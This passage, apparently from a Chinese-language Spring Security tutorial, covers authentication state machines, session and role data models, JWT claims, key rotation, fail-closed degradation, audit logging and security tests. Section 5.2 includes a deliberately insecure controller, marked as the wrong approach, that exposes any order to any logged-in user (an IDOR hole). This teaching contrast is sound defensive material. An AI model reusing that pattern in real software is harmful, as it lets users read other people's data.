    ANONYMOUS --> PRIMARY_VERIFIED: 密码 / 短信 / OIDC 成功
    PRIMARY_VERIFIED --> MFA_PENDING: 风险或策略要求 MFA
    PRIMARY_VERIFIED --> AUTHENTICATED: 无需 MFA
    MFA_PENDING --> AUTHENTICATED: 第二因子通过
    MFA_PENDING --> LOCKED: 多次失败
    AUTHENTICATED --> STEP_UP_REQUIRED: 执行高风险操作
    STEP_UP_REQUIRED --> AUTHENTICATED: 近期重新认证成功
    AUTHENTICATED --> REFRESHING: access 到期
    REFRESHING --> AUTHENTICATED: refresh 旋转成功
    REFRESHING --> REVOKED: 重放 / 会话失效
    AUTHENTICATED --> REVOKED: 注销 / 踢人 / 改密码
    AUTHENTICATED --> EXPIRED: 绝对有效期到期
    REVOKED --> [*]
    EXPIRED --> [*]
    LOCKED --> ANONYMOUS: 解锁 / 恢复
```

状态机带来三个好处：

- 不会在只验证密码后就错误签发“已完成 MFA”的 token；
- 每条转换都有前置条件、有效期、重试上限和审计事件；
- 前端能拿到稳定的业务状态码，如 `MFA_REQUIRED`、`SESSION_REVOKED`，而不是解析错误文案。

建议统一错误契约：

```json
{
  "code": "AUTH_MFA_REQUIRED",
  "message": "需要额外验证",
  "traceId": "01J...",
  "nextAction": "TOTP"
}
```

外部消息避免泄露账号是否存在；`traceId` 用于关联内部审计，但响应中不返回堆栈、SQL、密钥或 token。

## 4. 数据模型：用户、身份、会话、权限分离

```sql
CREATE TABLE auth_user (
    id              BIGINT PRIMARY KEY,
    status          VARCHAR(20) NOT NULL,
    session_version BIGINT NOT NULL DEFAULT 0,
    created_at      TIMESTAMP(6) NOT NULL DEFAULT CURRENT_TIMESTAMP(6)
);

CREATE TABLE auth_identity (
    id               BIGINT PRIMARY KEY,
    user_id          BIGINT NOT NULL,
    provider         VARCHAR(32) NOT NULL COMMENT 'PASSWORD/PHONE/GITHUB/OIDC',
    provider_subject VARCHAR(191) NOT NULL,
    password_hash    VARCHAR(255) NULL,
    verified_at      TIMESTAMP(6) NULL,
    UNIQUE KEY uk_provider_subject (provider, provider_subject),
    KEY idx_identity_user (user_id)
);

CREATE TABLE auth_session (
    id                  BINARY(16) PRIMARY KEY,
    user_id             BIGINT NOT NULL,
    token_family_id     BINARY(16) NOT NULL,
    device_id_hash      CHAR(64) NULL,
    status              VARCHAR(20) NOT NULL,
    auth_methods        VARCHAR(100) NOT NULL COMMENT 'pwd,totp,webauthn...',
    created_at          TIMESTAMP(6) NOT NULL,
    last_seen_at        TIMESTAMP(6) NOT NULL,
    absolute_expires_at TIMESTAMP(6) NOT NULL,
    revoked_at          TIMESTAMP(6) NULL,
    KEY idx_session_user (user_id, status),
    KEY idx_session_family (token_family_id)
);

CREATE TABLE auth_role (
    id BIGINT PRIMARY KEY,
    code VARCHAR(64) NOT NULL UNIQUE
);

CREATE TABLE auth_permission (
    id BIGINT PRIMARY KEY,
    code VARCHAR(128) NOT NULL UNIQUE
);

CREATE TABLE auth_user_role (
    user_id BIGINT NOT NULL,
    role_id BIGINT NOT NULL,
    PRIMARY KEY (user_id, role_id)
);

CREATE TABLE auth_role_permission (
    role_id BIGINT NOT NULL,
    permission_id BIGINT NOT NULL,
    PRIMARY KEY (role_id, permission_id)
);
```

建模说明：

- 手机号/邮箱应规范化并按隐私要求加密或脱敏，是否允许复用要有明确业务规则；
- `provider_subject` 使用第三方稳定的 subject，不把昵称或邮箱当唯一身份；
- `session_version` 用于“改密码后全端下线”；单设备下线使用 `auth_session.id`；
- 设备指纹只能作为风险信号，不能把易变、可伪造的指纹当唯一认证因子；
- 审计日志建议追加写、独立保留，不与可修改的业务表混用。

## 5. 授权设计：RBAC 只是起点

### 5.1 三层授权

| 层级 | 回答的问题 | 例子 |
|---|---|---|
| 路由 / 功能权限 | 能否调用这个功能？ | `ROLE_ADMIN` 才能进入后台 |
| 对象归属 | 能否操作这条数据？ | 用户只能读取自己的订单 |
| 属性 / 环境策略 | 当前条件下是否允许？ | 同租户、工作时间、金额低于审批阈值 |

RBAC 适合稳定的功能权限，ABAC 适合租户、地区、时间、金额等动态属性，ReBAC 适合“项目成员、文档协作者、组织上下级”等关系。真实系统经常组合使用。

### 5.2 防止“已登录但越权”

错误做法：

```java
@GetMapping("/orders/{id}")
public Order get(@PathVariable long id) {
    return orderRepository.findById(id).orElseThrow(); // 任意登录用户都能改 id 查看
}
```

正确做法之一：在查询条件中带上主体与租户边界，避免“先查出来再忘记判断”：

```java
@GetMapping("/orders/{id}")
public OrderView get(@PathVariable long id,
                     @AuthenticationPrincipal UserPrincipal principal) {
    return orderRepository
            .findViewByIdAndUserIdAndTenantId(
                    id, principal.userId(), principal.tenantId())
            .orElseThrow(() -> new ResponseStatusException(HttpStatus.NOT_FOUND));
}
```

管理端可把策略封装为可测试的授权组件：

```java
@PreAuthorize("@orderAuthorization.canRefund(authentication, #orderId)")
public void refund(long orderId) {
    orderService.refund(orderId);
}

@Component("orderAuthorization")
class OrderAuthorization {
    public boolean canRefund(Authentication authentication, long orderId) {
        UserPrincipal p = (UserPrincipal) authentication.getPrincipal();
        return p.permissions().contains("order:refund")
                && orderRepository.belongsToTenant(orderId, p.tenantId());
    }
}
```

返回 `404` 还是 `403` 要统一：对不应暴露对象存在性的接口，越权访问通常返回 `404`；后台审计仍记录真实拒绝原因。

## 6. 综合业务案例：商城用户端 + 管理端

### 6.1 业务规则

- 普通用户：密码、短信或第三方登录；允许 5 台设备在线；可查看自己的订单。
- 管理员：企业 OIDC 登录且必须 MFA；空闲 30 分钟、绝对 8 小时过期。
- 修改密码：验证旧密码或恢复流程，成功后所有 token family 失效。
- 导出客户数据：要求管理员在最近 5 分钟完成过 MFA（step-up）。
- 异常地域登录：先创建受限会话，完成二次验证后才允许支付或改安全设置。

```mermaid
flowchart TD
    A[登录请求] --> B[账号 / IP / 设备风险评估]
    B --> C{主体类型}
    C -->|普通用户| D[密码 / 短信 / OIDC]
    C -->|管理员| E[企业 OIDC]
    E --> F[MFA 必选]
    D --> G{风险高?}
    G -->|是| F
    G -->|否| H[建立标准会话]
    F -->|通过| H
    F -->|失败| X[拒绝并审计]
    H --> I{高风险操作?}
    I -->|否| J[按 RBAC + 归属校验授权]
    I -->|是| K{近期完成强认证?}
    K -->|否| L[Step-up 重新认证]
    K -->|是| J
    L -->|通过| J
```

### 6.2 Access Token 建议声明

```json
{
  "iss": "https://auth.example.com",
  "sub": "1001",
  "aud": ["shop-api"],
  "jti": "01J...",
  "sid": "session-uuid",
  "ver": 7,
  "tenant_id": "2001",
  "roles": ["USER"],
  "permissions": ["order:read:self"],
  "amr": ["pwd", "totp"],
  "auth_time": 1760000000,
  "iat": 1760000010,
  "exp": 1760000910
}
```

- `sid`：定位设备会话，支持单设备下线；
- `ver`：与用户会话版本比较，支持全端下线；
- `amr`：记录本次认证方式；
- `auth_time`：判断高风险操作是否需要 step-up；
- 不放手机号、身份证、住址等业务隐私；声明越多，token 越大且越容易陈旧。

第二部分代码为了突出 JWT 与旋转机制，先分别签发两个 token；生产实现应先创建 `auth_session`，再从同一个会话上下文同时签发 access/refresh，使 `sid`、`ver`、`amr`、绝对过期时间与 Refresh Token family 完全一致。

### 6.3 多设备会话管理

```text
GET    /auth/sessions              查看当前用户的设备会话
DELETE /auth/sessions/{sessionId}  踢掉指定设备
DELETE /auth/sessions              除当前设备外全部下线
```

列表只展示经过处理的信息：设备类型、首次登录时间、最近活动时间、粗粒度地区和“当前设备”标识。不要回传 refresh token hash、完整 IP、原始设备指纹。

设备上限应按事务或原子脚本执行：创建新会话时计算活跃数，超过上限则拒绝或淘汰最旧会话，并给被下线设备留下明确的撤销状态。

## 7. 密钥轮换与资源服务

手写 JJWT 适合学习和受控的第一方系统；需要标准 OAuth/OIDC、联合登录、客户端注册、授权同意、JWKS 和复杂登出时，优先采用成熟身份提供方或 Spring Authorization Server，不要从零实现协议服务器。

### 7.1 非对称签名与 JWKS

```mermaid
sequenceDiagram
    participant A as 认证服务
    participant J as JWKS endpoint
    participant R as 资源服务
    A->>A: 使用私钥 K2 签发<br/>header.kid=K2
    A->>J: 发布 K1、K2 公钥
    R->>J: 拉取并缓存 JWKS
    R->>R: 按 kid=K2 选择公钥验签
    Note over A,J: K1 保留到所有 K1 token 过期
    A->>J: 安全窗口后移除 K1
```

Spring Security 资源服务配置：

```yaml
spring:
  security:
    oauth2:
      resourceserver:
        jwt:
          issuer-uri: https://auth.example.com
```

`issuer-uri` 让资源服务通过授权服务器元数据发现 JWKS，并默认校验 `iss`。仍要按 API 配置 `aud` 校验和权限映射。JWKS 拉取需要合理超时、缓存和旧 key 保留策略，不能让认证服务短暂不可达直接拖垮所有 API。

### 7.2 轮换步骤

1. 先生成新私钥 K2 并把公钥发布到 JWKS；
2. 确认资源服务已能取得 K2；
3. 新 token 改用 K2 签发，旧 token 仍由 K1 验证；
4. 等待 K1 签发的 token 全部过期，再从 JWKS 移除 K1；
5. 若 K1 已泄露，不能等待自然过期：立即停止签发、吊销会话或提升版本，并按事件响应流程处置。

## 8. 故障与降级：认证默认 Fail-Closed

| 故障 | 读取公开内容 | 普通已登录接口 | 支付 / 管理后台 |
|---|---|---|---|
| 认证服务不可用 | 可继续 | 未过期 JWT 可本地验签 | 高风险动作若需 step-up 则拒绝 |
| Redis 撤销库不可用 | 不受影响 | 按风险决定短时拒绝或只读降级 | 拒绝，不能跳过撤销校验 |
| JWKS 刷新失败 | 不受影响 | 使用仍有效的缓存公钥 | 新 `kid` 无法验证时拒绝并告警 |
| 外部 OIDC 不可用 | 不受影响 | 现有本地会话可继续 | 新登录 / 重新认证不可用 |
| 短信服务不可用 | 不受影响 | 已登录用户不受影响 | 提供 Passkey/TOTP/恢复码等替代因子 |
| 系统时钟漂移 | 不受影响 | 可能误判 `exp/nbf` | NTP 告警；只允许很小 clock skew |

认证失败不要返回旧权限或伪造默认用户。允许降级的通常是“是否继续展示公开或低风险内容”，不是跳过身份与授权检查。

## 9. 审计、隐私与监控

### 9.1 审计事件最小字段

```json
{
  "eventType": "LOGIN_FAILED",
  "subjectId": "1001",
  "sessionId": "...",
  "clientId": "shop-web",
  "ipPrefix": "203.0.113.0/24",
  "deviceCategory": "desktop",
  "reasonCode": "BAD_CREDENTIALS",
  "traceId": "01J...",
  "occurredAt": "2026-09-28T09:30:00Z"
}
```

对外仍统一返回“用户名或密码错误”，内部 `reasonCode` 可区分用户不存在、密码错误、账号锁定，用于风控和排障。IP、设备和地理位置属于隐私数据，应定义用途、权限、保留期和删除策略。

### 9.2 指标

| 指标 | 关注点 |
|---|---|
| 登录成功率与 P95/P99 | 认证依赖或密码哈希参数是否造成延迟异常 |
| 各 reasonCode 失败数 | 撞库、枚举、配置错误或外部 IdP 故障 |
| MFA 挑战与通过率 | 是否过度打扰用户，是否存在绕过 |
| Refresh 成功 / 重放 / 失效 | token 泄露信号与客户端刷新 Bug |
| 401 / 403 比例 | 认证过期与授权配置问题要分开看 |
| JWKS 缓存年龄与未知 kid | 密钥轮换是否顺利 |
| 活跃会话与撤销延迟 | 踢人、改密码是否及时生效 |

日志规则：不记录密码、短信码、TOTP secret、完整 Cookie、Authorization Header、refresh token、身份证或完整手机号；JWT 最多记录不可逆指纹或 `jti`。

## 10. 测试与验收

### 10.1 Spring Security 授权测试

测试依赖：

```xml
<dependency>
    <groupId>org.springframework.security</groupId>
    <artifactId>spring-security-test</artifactId>
    <scope>test</scope>
</dependency>
```

```java
@WebMvcTest(OrderController.class)
class OrderSecurityTest {
    @Autowired MockMvc mvc;

    @Test
    void anonymousGets401() throws Exception {
        mvc.perform(get("/orders/1001"))
                .andExpect(status().isUnauthorized());
    }

    @Test
    void ownerCanReadOrder() throws Exception {
        var principal = new UserPrincipal(
                42L, 7L, List.of("USER"), Set.of("order:read:self"));
        var auth = UsernamePasswordAuthenticationToken.authenticated(
                principal, null, List.of(new SimpleGrantedAuthority("ROLE_USER")));
        mvc.perform(get("/orders/1001")
                .with(authentication(auth)))
                .andExpect(status().isOk());
    }

    @Test
    void normalUserCannotCallAdminApi() throws Exception {
        var principal = new UserPrincipal(
                42L, 7L, List.of("USER"), Set.of());
        var auth = UsernamePasswordAuthenticationToken.authenticated(
                principal, null, List.of(new SimpleGrantedAuthority("ROLE_USER")));
        mvc.perform(delete("/admin/users/99")
                .with(authentication(auth)))
                .andExpect(status().isForbidden());
    }
}
```

`ownerCanReadOrder` 还应准备“订单属于其他用户”的数据并断言 404/403；只有路由级 200 测试无法发现 IDOR。

### 10.2 Token 测试矩阵

- [ ] 正常 token 可通过；篡改 Header、Payload 或 Signature 必须失败。
- [ ] 过期、尚未生效、错误 `iss`、错误 `aud`、未知 `kid` 必须失败。
- [ ] ID Token 不能作为 API Access Token；其他业务签发的 token 不能混用。
- [ ] Access Token 过期后只允许用有效 Refresh Token 刷新。
- [ ] 20 个并发请求使用同一个 Refresh Token，最多一个成功，其余触发失效/重放策略。
- [ ] 注销、踢单设备、改密码、冻结账号分别验证正确失效范围。
- [ ] Redis / JWKS / 外部 IdP 故障时行为符合 fail-closed 与降级矩阵。
- [ ] Cookie 检查 `HttpOnly`、`Secure`、`SameSite`、`Path`，认证响应有 `Cache-Control: no-store`。
- [ ] CSRF、CORS、开放重定向、用户枚举、暴力破解、IDOR 均有自动化或渗透测试。
- [ ] 日志扫描确认没有密码、验证码和完整 token。

### 10.3 设计评审模板

每次新增登录方式或高风险接口，评审至少回答：

1. 主体是谁，身份如何绑定，账号合并是否可能被接管？
2. 凭证从哪里来、保存在哪里、如何轮换与撤销？
3. 哪些客户端或网络区域被信任，信任如何被证明？
4. token 校验哪些声明，是否可能跨服务或跨类型误用？
5. 授权是否包含对象归属、租户与动态条件？
6. 重放、并发、重复回调和消息重复如何处理？
7. 依赖故障时 fail-open 还是 fail-closed，业务依据是什么？
8. 用户如何找回账号，恢复流程是否比正常登录更弱？
9. 如何审计、告警、吊销和完成密钥泄露演练？
10. 有哪些自动化测试证明设计真的生效？

---

# 二十八、合并后的安全实现补充

## 认证深挖 1：计数与 TTL 必须是一个原子边界

前面的短信与登录限流片段引用下面的脚本。把 INCR 与 EXPIRE 分成两次请求，中间崩溃可能留下永久计数。固定窗口应只在首次计数时设 TTL；后续失败不不断续期。

```java
private static final org.springframework.data.redis.core.script.DefaultRedisScript<Long>
        ATOMIC_COUNTER_SCRIPT = new org.springframework.data.redis.core.script.DefaultRedisScript<>("""
        local n = redis.call('INCR', KEYS[1])
        if n == 1 then
            redis.call('EXPIRE', KEYS[1], ARGV[1])
        end
        return n
        """, Long.class);
```

该模板只负责计数生命周期，不负责所有限流策略。短信发送次数、账号失败次数、IP 与设备配额需分层控制；固定窗口在边界有突发，账号硬锁定还可能被攻击者用来拒绝服务。脚本参数由服务端提供并校验，不能允许客户端控制 TTL 或 Redis key。

短信发送失败后的重试也有不确定性：供应商可能已接受短信但响应丢失。保存发送请求身份、状态和挑战版本，避免反复换码导致用户拿到的码全部失效。生产中可存受保护的验证码摘要，手机号、用途和 challenge 必须共同绑定，不能让一个业务的验证码验证另一个业务。

## 认证深挖 2：Refresh Rotation 与恢复流程的边界

旋转需要原子地将旧凭据标为已使用并生成新凭据。合法客户端并发刷新也可能触发重用检测，应通过客户端 single-flight、服务端事务及明确的短期重放响应策略解决；不能简单取消重用检测。

更换手机、关闭 MFA、重置密码、绑定第三方身份和增加 Passkey 都可能改变账号控制权，应要求合适的近期认证与审计。账号恢复如果只依赖一个更弱的短信渠道，会削弱主登录采用强因子的收益。

## 认证深挖 3：OAuth 与 Passkey 示例的适用条件

授权码流程使用 PKCE、绑定浏览器事务的 state、严格重定向地址校验，以及 OIDC 场景的 nonce 与 ID Token 验证。OAuth Access Token 不等于 ID Token，第三方邮箱也不应未经验证就用于自动合并本地账号。[OAuth 安全 BCP](https://www.rfc-editor.org/rfc/rfc9700.html)。

Passkey 的 challenge、RP ID、Origin、签名与用户验证策略共同组成验证边界；只保存公钥并验证一条签名还不完整。复制旧框架配置骨架前，应确认所用 Spring Security 版本、依赖、凭据仓库与登录端点语义，不把示例中的 permitAll 配置当作业务授权方案。

测试同时覆盖正常登录、challenge 重放、错误 origin、绑定他人账号、恢复因子失效和权限撤销。Cookie/Session/JWT 的基础机制以本文前半部分为唯一主线，不再维护原 JWT 教程的第二套过滤器实现。

# 官方与安全资料

- [RFC 7519: JSON Web Token](https://datatracker.ietf.org/doc/html/rfc7519)
- [RFC 8725: JWT Best Current Practices](https://datatracker.ietf.org/doc/html/rfc8725)
- [Spring Security Authentication](https://docs.spring.io/spring-security/reference/servlet/authentication/)
- [Spring Security Session Management](https://docs.spring.io/spring-security/reference/servlet/authentication/session-management.html)
- [Spring Security Resource Server JWT](https://docs.spring.io/spring-security/reference/servlet/oauth2/resource-server/jwt.html)
- [Spring Security CSRF](https://docs.spring.io/spring-security/reference/servlet/exploits/csrf.html)
- [OWASP Authentication Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html)
- [OWASP Session Management Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html)
- [MDN Set-Cookie](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Set-Cookie)

安全协议、框架默认值和浏览器 Cookie 行为会更新，生产实现必须以实际版本官方资料和威胁模型为准。

实例：一个“版本核对卡”模板（最后一段的落地）。

```text
== 认证栈版本卡(随项目 README) ==
Spring Security: 6.4.x(43节显式保存 SecurityContext 的 6.x 语义)
Spring Session:  3.x(42节属性名按 3.x)
浏览器基线:      Chrome 12x+ / Safari 17+(SameSite 默认/第三方Cookie策略)
JDK:            21

待核对项(升级时重跑对应实验):
□ Spring Security 小版本升级 → 132/136节测试全套(默认行为漂移探测)
□ 浏览器策略更新 → 17节矩阵 + 143节七查(第三方 Cookie 收紧是高危区)
□ nimbus-jose-jwt 升级 → 133节坏Token表
→ 卡片的意义: "以实际版本为准"有据可查 — 每次升级跑一遍实验, 而不是背旧结论
```
